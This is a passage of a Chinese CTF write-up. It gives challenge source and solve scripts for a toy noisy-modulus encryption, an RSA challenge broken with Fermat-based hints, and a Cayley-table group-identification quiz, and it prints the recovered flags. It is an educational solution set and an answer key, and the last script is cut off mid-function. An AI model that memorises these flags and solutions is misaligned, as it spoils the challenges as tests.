2. **公钥 `public_keys`**：每个公钥 `pk_i` 的生成方式是 `pk_i = p * rand_multiplier + rand_offset`

   - `rand_multiplier` 是一个非常大的随机整数
   - `rand_offset` 是一个非常小的随机整数，范围是 `[1, 10]`
   - 这意味着 `pk_i` 非常接近 `p` 的某个倍数，如果我们计算 `pk_i % p`，结果就是 `rand_offset`
   - 由于所有的 `pk_i` 都共享同一个 `p`，这给了我们一个找到 `p` 的突破口，`p` 是所有 `(pk_i - r_i)` 的一个“近似”公因子，其中 `r_i` 是我们不知道的小偏移量
3. **密文 `ciphertext`**：每个密文 `c_i` 的生成方式是 `c_i = int(bit) + small_noise + large_noise`

   - `bit` 是 0 或 1
   - `small_noise` 是 `2 * random.randint(...)`，这意味着 `small_noise` **永远是偶数**
   - `large_noise` 是 `p * random.randint(...)`，这意味着 `large_noise` **永远是 `p` 的倍数**

**解题思路**

步骤一：恢复素数 `p`

我们观察公钥的结构 `pk_i = p * q_i + r_i`（这里用 `q_i` 代表 `rand_multiplier`，`r_i` 代表 `rand_offset`）。

因为我们不知道 `r_i`，所以不能直接通过求最大公约数（GCD）来找到 `p`。但是，`r_i` 的范围非常小（1到10）。我们可以利用这一点：

1. 任意选取一个公钥，比如 `pk_0`
2. 我们知道 `pk_0 = p * q_0 + r_0`，其中 `r_0` 是 1 到 10 之间的一个整数
3. 我们可以遍历 `r_0` 的所有可能值（从1到10）
4. 对于每一个猜测的 `r_guess`，我们计算 `M = pk_0 - r_guess`，如果我们的猜测是正确的那么 `M` 就是 `p * q_0` 的值
5. 现在 `M` 应该有两个大素数因子 `p` 和 `q_0`，我们可以对 `M`进行质因数分解，`p` 是一个128位的素数，所以我们只需要在因子中寻找一个128位的数
6. 找到一个候选的 `p` 之后我们需要验证它是否正确，可以用另一个公钥（比如 `pk_1`）来验证，如果 `p` 是正确的，那么 `pk_1 % p` 的结果应该也在 `[1, 10]` 这个范围内，如果满足这个条件，我们几乎可以肯定已经找到了正确的 `p`

步骤二：解密 `ciphertext`

观察密文的结构：`c_i = bit + small_noise + large_noise`

等式两边同时模 `p`：
`c_i % p = (bit + small_noise + large_noise) % p`
因为 `large_noise` 是 `p` 的倍数，所以 `large_noise % p = 0`
等式变为：`c_i % p = (bit + small_noise) % p`

然后再对这个结果模 2：
`(c_i % p) % 2 = (bit + small_noise) % 2`
因为 `small_noise` 是偶数，所以 `small_noise % 2 = 0`
等式变为：`(c_i % p) % 2 = bit % 2`

因为 `bit` 本身就是 0 或 1，所以 `bit % 2` 就是 `bit` 本身
得出结论： **`bit = (c_i % p) % 2`**

步骤三：恢复 flag

1. 遍历所有密文 `c_i`，使用上面的公式计算出每一位 `bit`
2. 将所有 `bit` 拼接成一个二进制字符串
3. 将二进制字符串按每8位进行分割
4. 将每个8位的二进制块转换为其对应的ASCII字符
5. 将所有字符拼接起来，就得到了原始的 flag

python

```python
1import ast
2from sympy import factorint
3
4with open("pk.txt", "r") as f:
5    public_keys = ast.literal_eval(f.read())
6
7with open("c.txt", "r") as f:
8    ciphertext = ast.literal_eval(f.read())
9
10def find_p(pks):
11    """
12    通过因式分解和验证来恢复素数 p
13    """
14    pk0 = pks[0]
15    pk1 = pks[1] # 用于验证
16
17    # 遍历 r_offset 的所有可能值 (1 到 10)
18    for r_guess in range(1, 11):
19        print(f"[*] 正在尝试 r_offset = {r_guess}...")
20
21        # M = pk0 - r_guess 应该是 p * q0
22        M = pk0 - r_guess
23
24        # 对 M 进行质因数分解
25        try:
26            factors = factorint(M)
27        except Exception as e:
28            print(f"因式分解失败: {e}")
29            continue
30
31        # 遍历所有因子，寻找128位的素数 p
32        for p_candidate, _ in factors.items():
33            # 检查候选 p 的位数是否为 128
34            if p_candidate.bit_length() == 128:
35                print(f"    [*] 找到一个128位的候选 p: {p_candidate}")
36
37                # 使用另一个公钥进行验证
38                # 如果 p 是正确的，pk1 % p_candidate 的结果应该在 [1, 10] 内
39                remainder = pk1 % p_candidate
40                if 1 <= remainder <= 10:
41                    print(f"    [+] 验证成功！remainder = {remainder}")
42                    return p_candidate
43                else:
44                    print(f"    [-] 验证失败。remainder = {remainder}")
45
46    return None
47
48p = find_p(public_keys)
49if p:
50    print(f"\n成功找到 p: {p}")
51else:
52    print("\n未能找到 p，解密失败。")
53    exit()
54
55binary_flag = ""
56for c_i in ciphertext:
57    # bit = (c_i % p) % 2
58    bit = (c_i % p) % 2
59    binary_flag += str(bit)
60
61print(f"\n恢复的二进制字符串长度: {len(binary_flag)}")
62
63flag = ""
64for i in range(0, len(binary_flag), 8):
65    byte = binary_flag[i:i+8]
66    if len(byte) == 8:
67        char_code = int(byte, 2)
68        flag += chr(char_code)
69
70print(flag)
71
```

#### FLAG

flag

```
🚩flag{3235c1ab-6830-480f-b5e0-39be40b94a7d}
```

### RSA_revenge

#### Challenge

> Fermat和Euler在week1被击败了，这次他们大大升级卷土重来，聪明的你掏出了骨传导耳机和爆破弹，你能打出漂亮的防守吗？（方法不止一种哦，聪明的你能想到吗？）
>
> 【难度：困难】

python

```python
1# 这段脚本把 flag 拆成两半并分别加密
2
3from Crypto.Util.number import *
4import random
5
6
7# 原始 flag
8flag = b'flag{???????????????????}'
9length = len(flag)
10
11# 把 flag 分成前后两半，分别转换为整数 m1, m2
12m1 = bytes_to_long(flag[:length//2])
13m2 = bytes_to_long(flag[length//2:])
14
15# ------------------------- par1: 构造第1类模 n1 并加密 m -------------------------
16def par1(m):
17
18    lst = []
19    # 选取 3 个不同的大素数（每个 512 bit）
20    while len(lst) < 3:
21        prime = getPrime(512)
22        if prime not in lst:
23            lst.append(prime)
24            print(prime)
25
26    # n1 = ∏ p_i^{t_i}，其中每个素因子 p_i 被随机提升到 2到7 的小幂
27    n1 = 1
28    for prime in lst:
29        tmp = random.randint(2, 7)   # 指数 tmp 在 2到7 之间
30        print(tmp)
31        n1 *= prime ** tmp
32
33    e = 65537
34    # 在模 n1 下对 m 做 RSA 加密
35    c1 = pow(m, e, n1)
36
37    # 输出素因子列表、模 n1、密文 c1
38
39    print(f"list：{lst}")
40    print(f"n1={n1}")
41    print(f"c1={c1}")
42
43
44# ------------------------- par2: 构造第2类模 n2 并加密 m，给出多个 hint -------------------------
45def par2(m):
46
47    # 随机选三个不同的大素数 p2,q2,r2（每个 512 bit），并把它们相乘得到 n2
48    while True:
49        p2 = getPrime(512)
50        q2 = getPrime(512)
51        r2 = getPrime(512)
52        if p2 != q2 and p2 != r2 and q2 != r2:
53            break
54
55    n2 = p2 * q2 * r2
56
57
58    hint1 = pow(m, p2 * q2, n2)
59    hint2 = pow(m, r2, n2)        # 怎么用好 hint1 和 hint2 呢？试一试 Fermat 吧！
60    hint3 = p2 + q2               # hint3 很关键 —— 想想如果你知道 p+q 和 p*q，就能做什么？
61
62    e = 65537
63    c2 = pow(m, e, n2)
64
65    print(f"n2={n2}")
66    print(f"hint1={hint1}")
67    print(f"hint2={hint2}")
68    print(f"hint3={hint3}")
69    print(f"c2={c2}")
70
71
72# 分别运行两部分，对 flag 的前半段/后半段加密并输出相关提示
73par1(m1)
74par2(m2)
75
76
77'''
78list：[8477643094111283590583082266686584577185935117516882965276775894970480047703089419434737653896662067140380478042001964249802246254766775288215827674566239, 7910991244809724334133464066916251012653855854025088993280923310153569870514093484293150987057836939645880428872351249598065661847436809250099607617398229, 12868663117540247120940164330605349884925779832327002530579867223566756253418944553917676755694242046142851695033487706750006566539584075228562544644953317]
79n1=1103351600126529748374237534378639752005563260397057273760573608668234841858898339963615180586483636658319719258259564340229731088477043006707066258091746453519875771328756343070392346553837475869985292233339882321767365588480914243055530194543710833400735694644740966837509139443272712871728933520755003149497543272631963356726446399042360341133139923381402765176034620742095462597690819317740258280338778466308360122325510768573457366480478480385099879072314101166576014811788437611871531848011762293407180575205681864374034973560073644731757180275405672624629974899658185645498677923049149478738083257882839079796420483489134608949730373829870700049152830490730902518823469250714236113622490232617166274965015245948264281265453208875232918994116540222173029738472689551464384951129495828658025526216028826258099588572669439254177489891457890498930044291769038333452721765661715836795838845421437984152253836745540547878024331492328801233425013069672422548913381714868180440419922587534373534388179645778998201569812711853469607955639409976100938326204393436455902117700715705355730254907473694496862186927081288536664564066273905636691443629865742113665395817897790346568115147261785693069547062993147965228097215778787698574672103567611954541526351385121096946876318405181900957517179318858167322380305506577864659070587276190351263272904670121000123739762817165611376508091511049581310489960967300251226150505529874043827860587179066433478573304632672443028389332137578559069790875583860034559992961597964011009181097461053565357444468759142467793785272517357594961007684369171923169825343428400994582000709315829746271356743493827706669902956302087422710335869361908872578360718630332916867987882367454381486160119341248986730614715669587555561672656107579415221691270769054441036888212622679174466809685017295395823904506545225068526453243179279430769878809345179954207934650512040934969514434321887565917951423932360150276928683390148666338790317001765138293050858448249492058987889761085236104153306884365020403974305552987123976314900738336243171779096705121428628914344115125836293982077268043357822313817090167616525512714228298048543723340688062975654817272989686281447834032081689520522343318726816659742944874587243087717935463623631288732784108299093601104113561688659145661286269339180833210463
80c1=1091994761217634826072124019708574984391652131019528859451478177360336520455071879664626056517127684886792263267184750289726966173475531785135908239241367011964947254146686336678625127107000203921535502636024125382397949549706019108806905113568387688784083651867765356465676713044867529224095280990952281722377729904633765755308727317586804384907594623294542255582608130775388385053656500091188492219892541287152759373311871679053567569991598739628072091647402994694057021522875429987401797108991466209720726320411739418901734326490258573985380323870664455719118307333460877640654186421881374126846465164012283741829305792336376443671697322944983680753186871994926812712407530175535547953488409667363778877011722921746615125168842335755090712330314248078688305813574126414154357295682111730319771541764882123530538798904329448342477283010679916534388272354852606444335501019923314748714020060783702757991765107811664795881473290112012642711848840732656792842975595985262637352884148989392358729413049666423809444629233355604344713121576947744271550672311509709353155584615401385981281541568915650140285513857950097872392262841978506457072907666348887936981254691271750737368646952613446340505887570613771043863966115924851279285010321193299940403084752305457659188900451883509679442577291500194294702408740417770241347854055121038455584689346661759142226424655750649030196509606345959868857460928822458178193914427975718432613693148519385509070885413086890691471063639321214058351800789483569828355240522324245612035847073723555128381268497293297681153943700076717509367055194706714770699658667364019792069384855913700111098207862666478388154325649690787295929427544059466206456378068191323286585251490682952650730101051661446454500997013269750318207079005140046631065420740924251847948208391204635801689730778074655515676216581230345037704163062457051532737078339281175699645868527505281984564077081473213204937490995858702477009964928872064904754834804222961572810639265783286770899262602346777948115933216112376126550352514674411338374863486761612733848198090788549337632188615953986569772932102409611086086895003705261003974939487286850347660140334361903821934552381535024019082394626749532280515222512480387681995937963724398131252527927016338174692268363933916957519992512787514236065140642709723084266949
81
82n2=1069018081462192233874980694931144545150390355151142000407896565228521856087497130221328822828336193888433906258622424173888905902703892967253752403237818439004204769185744957222426788163474091322195131517000927031632213563726678357776820914860304114493023487392954636569155416533134778017635963554249754152905136768251720862406591818283210776943594065154793598910172412634428403766286774221252340847853800584819732893065160890727141088203583945705491817754798199
83hint1=495128350277196206878301144662871873237030348510695923954264742873861239639964327065778936381957512315649691671343380037835210964239285388639258116089512827565613815144843995253866231195560373946746849139176701974882655518646303907103018798645711804858249793838527221003421990186067508970406658504653011309012705975088331579176215562874130854040538446696646570783420605205142219423250083326857924937357413604293802370900521919578742651150371880416910794941782372
84hint2=30328561797365977072611520167046226865857127358764834983211668172910299946455309984910564878419440651867811045905957544019080032899770755776597512870488988655573901143704158135658656276142062054235425241921334990614594054774876139797881802290465401101513930547809082303438739954539239681192173563314964619128522116071538744700209974655230351192503911493028021717763873423132332205605117704777006410273001461242351682504368760936763922017247768057874236213463076
85hint3=20884722618082876001516601155402590958389763080024067634953470674302186115943562475648388511118550021010685094074280890845364756164094187193286427464829840
86c2=548415661734126053738347374438337003873176731288953351164055019598761821990636552806558989407452529293973596759395078164177029251755832478675308995116633955485067347066419466003081030015784908106772410713523387155248930421498438336128348929737424937920603679054765413736671822930257854740643178209639013528748572597042833138551717910328899462934527011212318128877188460373648545379405946354668400634037669394938860103705689139981117990256660685216959315741336968
87'''
```

#### Solution

**第 1 部分 (`par1` 解密 `m1`)**

1. **目标**：解密 `c1` 得到 `m1`，这是一个 RSA 加密，但模数 `n1` 不是两个素数的乘积，而是 `p1^t1 * p2^t2 * p3^t3`
2. **关键**：要进行 RSA 解密，我们需要计算私钥 `d1`，这需要欧拉函数 `phi(n1)`
3. **欧拉函数计算**：
   - 对于 `n = p^k`，`phi(p^k) = p^k - p^(k-1) = p^(k-1) * (p-1)`
   - 欧拉函数是积性函数，所以 `phi(n1) = phi(p1^t1) * phi(p2^t2) * phi(p3^t3)`
4. **解密步骤**：
   - 从 `par1` 的输出中我们直接获得了素数列表 `lst` 和对应的指数 `t_i`
   - 利用上面的公式计算出 `phi(n1)`
   - 计算私钥 `d1 = inverse(e, phi(n1))`
   - 解密得到 `m1 = pow(c1, d1, n1)`

**第 2 部分 (`par2` 解密 `m2`)**

1. **目标**：解密 `c2` 得到 `m2`，这是一个三素数 RSA 问题 (`n2 = p2 * q2 * r2`)，但我们有几个强大的 `hint`
2. **利用 `hint` 分解 `n2`**：
   - `hint2 = pow(m, r2, n2)`：根据费马小定理 `m^r2 ≡ m (mod r2)`，因此我们可以推断出 `hint2 ≡ m (mod r2)`
   - 因为 `c2 = pow(m, e, n2)`，所以 `c2 ≡ m^e (mod r2)`
   - 将 `m ≡ hint2 (mod r2)` 代入上式得到 `c2 ≡ hint2^e (mod r2)`
   - 这意味着 `c2 - hint2^e` 是 `r2` 的倍数，同时 `n2` 也是 `r2` 的倍数，因此我们可以通过计算 `gcd(c2 - pow(hint2, e, n2), n2)` 来求出 `r2`
   - `hint3 = p2 + q2`：一旦求出 `r2` 就可以计算 `p2q2 = n2 // r2`
   - 现在知道了 `p2 + q2` 的值 (`S = hint3`) 和 `p2 * q2` 的值 (`P = n2 // r2`)，可以解一个一元二次方程 `x^2 - S*x + P = 0` 来求出 `p2` 和 `q2`，方程的解是 `(S ± sqrt(S^2 - 4P)) / 2`
3. **解密步骤**：
   - 使用上述 `gcd` 技巧求出 `r2`
   - 计算 `p2q2 = n2 // r2`
   - 使用 `hint3` 和 `p2q2` 解二次方程，得到 `p2` 和 `q2`
   - 计算 `phi(n2) = (p2 - 1) * (q2 - 1) * (r2 - 1)`
   - 计算私钥 `d2 = inverse(e, phi(n2))`
   - 解密得到 `m2 = pow(c2, d2, n2)`

最后把 `m1` 和 `m2` 转换回字节并拼接

python

```python
1from Crypto.Util.number import *
2import math
3
4list = ...
5n1 = ...
6c1 = ...
7
8n2 = ...
9# hint1 没用上
10hint2 = ...
11hint3 = ...
12c2 = ...
13
14e = 65537
15
16# ========================= Part 1: 解密 m1 =========================
17
18# 从 n1 和素数列表 list 中恢复每个素数的指数
19factors = {}
20temp_n1 = n1
21for p in list:
22    if p == 0: continue # 防止列表未填充时出错
23    count = 0
24    while temp_n1 % p == 0:
25        temp_n1 //= p
26        count += 1
27    factors[p] = count
28
29# 计算 phi(n1)
30# phi(p^k) = p^(k-1) * (p-1)
31phi_n1 = 1
32for p, t in factors.items():
33    phi_n1 *= (p**(t-1) * (p-1))
34
35# 计算私钥 d1
36d1 = inverse(e, phi_n1)
37
38# 解密 m1
39m1 = pow(c1, d1, n1)
40flag1 = long_to_bytes(m1)
41
42# ========================= Part 2: 解密 m2 =========================
43# 利用 hint2 和 c2 求出 r2
44# 因为 hint2 ≡ m (mod r2), c2 ≡ m^e (mod r2)
45# 所以 c2 - hint2^e ≡ 0 (mod r2)
46# 因此 r2 是 gcd(c2 - pow(hint2, e, n2), n2) 的一个因子（在此题中就是r2本身）
47temp_val = (c2 - pow(hint2, e, n2)) % n2
48r2 = GCD(temp_val, n2)
49
50# 计算 p2*q2
51p2q2 = n2 // r2
52
53# 利用 hint3 = p2+q2 和 p2q2 来求解 p2, q2
54# 解一元二次方程 x^2 - (p2+q2)x + p2q2 = 0
55S = hint3  # p2 + q2
56P = p2q2   # p2 * q2
57delta = S*S - 4*P
58
59if delta < 0:
60    print("[!] 无法分解 p2 和 q2 (delta < 0)")
61else:
62    sqrt_delta = math.isqrt(delta)
63    if sqrt_delta * sqrt_delta != delta:
64        print("[!] 无法分解 p2 和 q2 (delta 不是完全平方数)")
65    else:
66        p2 = (S + sqrt_delta) // 2
67        q2 = (S - sqrt_delta) // 2
68
69        # 验证分解是否正确
70        if p2 * q2 * r2 == n2:
71            # 计算 phi(n2)
72            phi_n2 = (p2 - 1) * (q2 - 1) * (r2 - 1)
73
74            # 计算私钥 d2
75            d2 = inverse(e, phi_n2)
76
77            # 解密 m2
78            m2 = pow(c2, d2, n2)
79            flag2 = long_to_bytes(m2)
80
81            flag = flag1 + flag2
82            print(flag)
83        else:
84            print("[!] 分解出的素数不正确")
```

#### FLAG

flag

```
🚩flag{Ooooo6_y0u_kn0w_F3rm@t_and_Eu13r_v3ry_w3ll!!}
```

### 群论小测试

#### Challenge

> 扣”循环群“变成群论高手
>
> 【难度：中等】

python

```python
1# Sage 9.3
2
3from __future__ import annotations
4import os
5import random
6import sys
7
8try:
9    from sage.all import (
10        SymmetricGroup, AlternatingGroup, DihedralGroup,
11        CyclicPermutationGroup, QuaternionGroup, AbelianGroup
12    )
13except Exception as e:
14    sys.stderr.write("This script must be run with SageMath")
15    raise
16
17# --------------------------- Config ---------------------------
18ROUNDS_NEEDED = 5
19
20from secret import FLAG
21
22CATALOG = [
23    # (human_key, constructor_callable, accepted_aliases)
24    ("C2",  lambda: CyclicPermutationGroup(2),   {"C2","C_2","Z2","Z_2","CYCLIC2"}),
25    ("C3",  lambda: CyclicPermutationGroup(3),   {"C3","C_3","Z3","Z_3","CYCLIC3"}),
26    ("C4",  lambda: CyclicPermutationGroup(4),   {"C4","C_4","Z4","Z_4","CYCLIC4"}),
27    ("C5",  lambda: CyclicPermutationGroup(5),   {"C5","C_5","Z5","Z_5","CYCLIC5"}),
28    ("C6",  lambda: CyclicPermutationGroup(6),   {"C6","C_6","Z6","Z_6","CYCLIC6"}),
29    ("C7",  lambda: CyclicPermutationGroup(7),   {"C7","C_7","Z7","Z_7","CYCLIC7"}),
30    ("C8",  lambda: CyclicPermutationGroup(8),   {"C8","C_8","Z8","Z_8","CYCLIC8"}),
31    ("C9",  lambda: CyclicPermutationGroup(9),   {"C9","C_9","Z9","Z_9","CYCLIC9"}),
32    ("C10", lambda: CyclicPermutationGroup(10),  {"C10","C_10","Z10","Z_10","CYCLIC10"}),
33    ("V4",  lambda: AbelianGroup([2,2]),         {"V4","K4","KLEIN4","KLEINGROUP","C2XC2","C2*C2","Z2XZ2","Z2*Z2"}),
34    ("S3",  lambda: SymmetricGroup(3),           {"S3","S_3","SYM3","D3","D_3","DIHEDRAL6"}),
35    ("S5",  lambda: SymmetricGroup(5),           {"S5","S_5","SYM5"}),
36    ("D4",  lambda: DihedralGroup(4),            {"D4","D_4","DIHEDRAL8","D8","D_8"}),
37    ("D5",  lambda: DihedralGroup(5),            {"D5","D_5","DIHEDRAL10"}),
38    ("D6",  lambda: DihedralGroup(6),            {"D6","D_6","DIHEDRAL12"}),
39    ("Q8",  lambda: QuaternionGroup(),           {"Q8","Q_8","QUATERNION","QUATERNION8"}),
40    ("A4",  lambda: AlternatingGroup(4),         {"A4","A_4","ALT4"}),
41    ("A5",  lambda: AlternatingGroup(5),         {"A5","A_5","ALT"}),
42]
43
44MAX_ORDER =10
45
46# --------------------------- Helpers ---------------------------
47
48def normalize_answer(s: str) -> str:
49    s = s.strip().upper()
50    s = s.replace("×","X").replace("*","X").replace("-","")
51    s = s.replace("_","").replace(" ","").replace(".","")
52    return s
53
54
55def pick_group():
56    pool = []
57    for key, ctor, aliases in CATALOG:
58        G = ctor()
59        if MAX_ORDER is None or G.order() <= MAX_ORDER:
60            pool.append((key, ctor, aliases))
61    key, ctor, aliases = random.choice(pool)
62    G = ctor()
63    return key, G, aliases
64
65
66def cayley_table_random_labels(G):
67    elems = list(G)
68    n = len(elems)
69    perm = list(range(n))
70    random.shuffle(perm)
71
72    idx_by_elem = {elems[i]: perm[i] for i in range(n)}
73
74    elem_by_label = [None]*n
75    for i, e in enumerate(elems):
76        elem_by_label[idx_by_elem[e]] = e
77
78    T = [[None]*n for _ in range(n)]
79    for a in range(n):
80        for b in range(n):
81            prod = elem_by_label[a] * elem_by_label[b]
82            T[a][b] = idx_by_elem[prod]
83    return T
84
85
86def print_table(T):
87    n = len(T)
88    # Header row
89    header = [" "] + [str(j) for j in range(n)]
90    print(" ".join(h.rjust(3) for h in header))
91    print("-" * (4*n))
92    for i in range(n):
93        row = [str(i)] + [str(T[i][j]) for j in range(n)]
94        print(" ".join(x.rjust(3) for x in row))
95
96"""
97def prompt(msg: str) -> str:
98    sys.stdout.write(msg)
99    sys.stdout.flush()
100    return sys.stdin.readline()
101"""
102
103# --------------------------- Game Loop ---------------------------
104
105def main():
106    random.seed(os.urandom(16))
107    print("Welcome to the Cayley Table Group-ID Quiz!\n")
108    print(f"Identify {ROUNDS_NEEDED} groups correctly to get the flag.\n")
109    correct = 0
110    round_no = 0
111    while correct < ROUNDS_NEEDED:
112        round_no += 1
113        key, G, aliases = pick_group()
114        T = cayley_table_random_labels(G)
115        print(f"Round {round_no}: The table below is a group of order n={len(T)}.")
116        print("Elements are anonymized as 0..n-1. Multiplication is row * column.\n")
117        print_table(T)
118        ans = input("\nYour answer (e.g., C4, Z6, S3, D4, V4, Q8, A4, S4): ")
119        if not ans:
120            print("No input detected. Exiting.")
121            return
122        norm = normalize_answer(ans)
123        if norm in aliases:
124            correct += 1
125            print(f"✅ Correct! Progress: {correct}/{ROUNDS_NEEDED}\n")
126        else:
127            # Small hint to keep it fun without giving away.
128            abelian = all(T[i][j] == T[j][i] for i in range(len(T)) for j in range(len(T)))
129            hint = "abelian" if abelian else "non-abelian"
130            print(f"❌ Incorrect. Hint: the group is {hint}, order {len(T)}. Try the next one!\n")
131    print(f"\n🎉 Congrats! Here is your flag: {FLAG}")
132
133
134if __name__ == "__main__":
135    try:
136        main()
137    except KeyboardInterrupt:
138        print("\nBye!")
```

#### Solution

本挑战是一个基于群论的识别游戏。服务器会提供一个群的凯莱表（乘法表），但群元素的标签（0 到 n-1）是随机打乱的。我们需要在5轮中正确地识别出凯莱表所代表的群，从而获得 flag。服务器从一个预定义的群目录中选择群，且群的阶数不超过10。

**解题思路**

由于元素的标签是匿名的，我们无法通过直接比较凯莱表来识别群。解决此问题的关键在于利用群的**同构不变量**——这些属性不随元素的重新标记而改变。对于阶数较小的有限群，以下三个不变量的组合足以唯一地识别它们：

1. **群的阶 (Order)**：群中元素的数量 `n`。这是最基本的不变量，可以直接从凯莱表的维度 `n x n` 得到。
2. **交换性 (Abelian Property)**：群是否是阿贝尔群（即乘法满足交换律）。这可以通过检查凯莱表是否沿主对角线对称来判断（即 `T[i][j] == T[j][i]` 对所有 `i, j` 成立）。
3. **元素阶的分布 (Element Order Distribution)**：群中所有元素的阶（Order）构成的多重集。一个元素 `g` 的阶是指最小的正整数 `k` 使得 `g^k` 等于单位元 `e`。这个分布是识别群同构类型的强大指纹。

解题策略是：

1. **构建指纹库**：离线预计算服务器 `CATALOG` 中所有可能出现的群（阶小于等于10）的指纹。每个群的指纹由其 `(阶, 是否为交换群, 排序后的元素阶列表)` 构成。
2. **在线分析**：对于服务器在每一轮发来的凯莱表，我们在线计算其对应的指纹。
3. **匹配与回答**：将在线计算出的指纹与预计算的指纹库进行匹配，找到对应的群的名称，然后发送给服务器。

**解题步骤**

**步骤一：构建指纹库**

我们首先需要分析服务器代码中的 `CATALOG` 列表，找出所有阶数小于等于10的群，并计算它们的指纹。

| 群名称 | 阶 (Order) | 是否交换 (Abelian) | 元素阶分布 (排序后) | 指纹 |
| --- | --- | --- | --- | --- |
| **C2** | 2 | True | 1, 2 | `(2, True, (1, 2))` |
| **C3** | 3 | True | 1, 3, 3 | `(3, True, (1, 3, 3))` |
| **V4** | 4 | True | 1, 2, 2, 2 | `(4, True, (1, 2, 2, 2))` |
| **C4** | 4 | True | 1, 2, 4, 4 | `(4, True, (1, 2, 4, 4))` |
| **C5** | 5 | True | 1, 5, 5, 5, 5 | `(5, True, (1, 5, 5, 5, 5))` |
| **S3** | 6 | False | 1, 2, 2, 2, 3, 3 | `(6, False, (1, 2, 2, 2, 3, 3))` |
| **C6** | 6 | True | 1, 2, 3, 3, 6, 6 | `(6, True, (1, 2, 3, 3, 6, 6))` |
| **C7** | 7 | True | 1, 7, 7, 7, 7, 7, 7 | `(7, True, (1, 7, 7, 7, 7, 7, 7))` |
| **D4** | 8 | False | 1, 2, 2, 2, 2, 2, 4, 4 | `(8, False, (1, 2, 2, 2, 2, 2, 4, 4))` |
| **Q8** | 8 | False | 1, 2, 4, 4, 4, 4, 4, 4 | `(8, False, (1, 2, 4, 4, 4, 4, 4, 4))` |
| **C8** | 8 | True | 1, 2, 4, 4, 8, 8, 8, 8 | `(8, True, (1, 2, 4, 4, 8, 8, 8, 8))` |
| **C9** | 9 | True | 1, 3, 3, 9, 9, 9, 9, 9, 9 | `(9, True, (1, 3, 3, 9, 9, 9, 9, 9, 9))` |
| **D5** | 10 | False | 1, 2, 2, 2, 2, 2, 5, 5, 5, 5 | `(10, False, (1, 2, 2, 2, 2, 2, 5, 5, 5, 5))` |
| **C10** | 10 | True | 1, 2, 5, 5, 5, 5, 10, 10, 10, 10 | `(10, True, (1, 2, 5, 5, 5, 5, 10, 10, 10, 10))` |

这些指纹在给定的群列表中是唯一的。我们将这些数据硬编码到一个 Python 字典中，用于快速查找。

**步骤二：编写自动化脚本 (Online)**

我们使用 `pwntools` 库来与服务器进行交互。脚本的核心逻辑分为两部分：解析凯莱表和计算其指纹。

1. **解析凯莱表 (`parse_table`)**:

   - 从服务器的输出中，通过正则表达式 `order n=(\d+)` 找到群的阶 `n`。
   - 定位到表格数据前的 `---` 分隔线。
   - 从分隔线后读取 `n` 行数据。
   - 将每一行字符串解析为数字列表，并去掉行号，最终构建一个 `n x n` 的整数矩阵。
2. **识别群 (`identify_group`)**:

   - **计算阶**: `n = len(table)`。
   - **判断交换性**: 遍历表格，检查 `table[i][j] == table[j][i]` 是否对所有 `i, j` 成立。
   - **寻找单位元**: 遍历所有元素 `i`（从0到 `n-1`），找到那个满足 `table[i][j] == j` (行) 且 `table[j][i] == j` (列) 的 `i`。这个 `i` 就是单位元的匿名标签。
   - **计算元素阶分布**:
     - 对于每一个元素 `x`（标签为 `i`），初始化其阶 `order = 1`。
     - 计算 `x^2 = table[i][i]`, `x^3 = table[table[i][i]][i]`, … 直到结果等于单位元的标签。
     - 迭代的次数就是元素 `x` 的阶。
     - 收集所有 `n` 个元素的阶。
   - **生成指纹**: 将 `(阶, 交换性, 排序后的元素阶列表)` 组合成一个元组。
   - **匹配**: 在预计算的指纹库中查找这个元组，返回对应的群名称。

python

```python
1from pwn import *
2import re
3
4HOST = ...
5PORT = ...
6ROUNDS_NEEDED = 5
7
8# 预计算的群指纹
9# 格式: (order, is_abelian, sorted_tuple_of_element_orders) -> "GroupName"
10FINGERPRINTS = {
11    # Order 2
12    (2, True, (1, 2)): "C2",
13    # Order 3
14    (3, True, (1, 3, 3)): "C3",
15    # Order 4
16    (4, True, (1, 2, 2, 2)): "V4",
17    (4, True, (1, 2, 4, 4)): "C4",
18    # Order 5
19    (5, True, (1, 5, 5, 5, 5)): "C5",
20    # Order 6
21    (6, True, (1, 2, 3, 3, 6, 6)): "C6",
22    (6, False, (1, 2, 2, 2, 3, 3)): "S3",
23    # Order 7
24    (7, True, (1, 7, 7, 7, 7, 7, 7)): "C7",
25    # Order 8
26    (8, True, (1, 2, 4, 4, 8, 8, 8, 8)): "C8",
27    (8, False, (1, 2, 2, 2, 2, 2, 4, 4)): "D4",
28    (8, False, (1, 2, 4, 4, 4, 4, 4, 4)): "Q8",
29    # Order 9
30    (9, True, (1, 3, 3, 9, 9, 9, 9, 9, 9)): "C9",
31    # Order 10
32    (10, True, (1, 2, 5, 5, 5, 5, 10, 10, 10, 10)): "C10",
33    (10, False, (1, 2, 2, 2, 2, 2, 5, 5, 5, 5)): "D5",
34}
35
36def parse_table(data):
37    """
38    从服务器输出中稳健地解析出凯莱表。
39    通过先找到阶n，再定位分隔符，然后读取n行来确保表格的完整性。
40    """
41    lines = data.decode().splitlines()
42    table = []
43    n = None
44
45    # 1. 从介绍文本中找到群的阶 n
46    for line in lines:
47        match = re.search(r'order n=(\d+)', line)
48        if match:
49            n = int(match.group(1))
50            break
51
52    if n is None:
53        log.error("Could not find group order 'n=...' in the output.")
54        return []
55
56    # 2. 找到表格前的 '---' 分隔线
57    try:
58        separator_index = next(i for i, line in enumerate(lines) if '---' in line)
59    except StopIteration:
60        log.error("Could not find table separator '---' in the output.")
61        return []
62
63    # 3. 从分隔线后精确地读取 n 行数据
64    table_data_lines = lines[separator_index + 1 : separator_index + 1 + n]
65
66    if len(table_data_lines) < n:
67        log.error(f"Expected {n} table rows, but only found {len(table_data_lines)}.")
68        return []
69
70    # 4. 解析每一行
71    for i, line in enumerate(table_data_lines):
72        try:
73            # 按空格分割，并过滤掉空字符串，然后转换为整数
74            parts = [int(p) for p in line.split()]
75            # 验证该行是否包含 n+1 个数字 (行号 + n个数据)
76            if len(parts) == n + 1:
77                table.append(parts[1:])
78            else:
79                log.error(f"Row {i} is malformed. Expected {n+1} numbers, got {len(parts)}. Line: '{line}'")
80                return []
81        except ValueError:
82            log.error(f"Could not parse numbers in row {i}. Line: '{line}'")
83            return []
84
85    return table
86
87
88def identify_group(table):
89    """根据凯莱表计算指纹并识别群"""
90    n = len(table)
91    if n == 0:
92        return None
93
94    # 1. 检查交换性 (is_abelian)
95    is_abelian = all(table[i][j] == table[j][i] for i in range(n) for j in range(n))
96
97    # 2. 找到单位元 (identity element)
98    identity_label = -1
99    for i in range(n):
100        is_identity_row = (table[i] == list(range(n)))
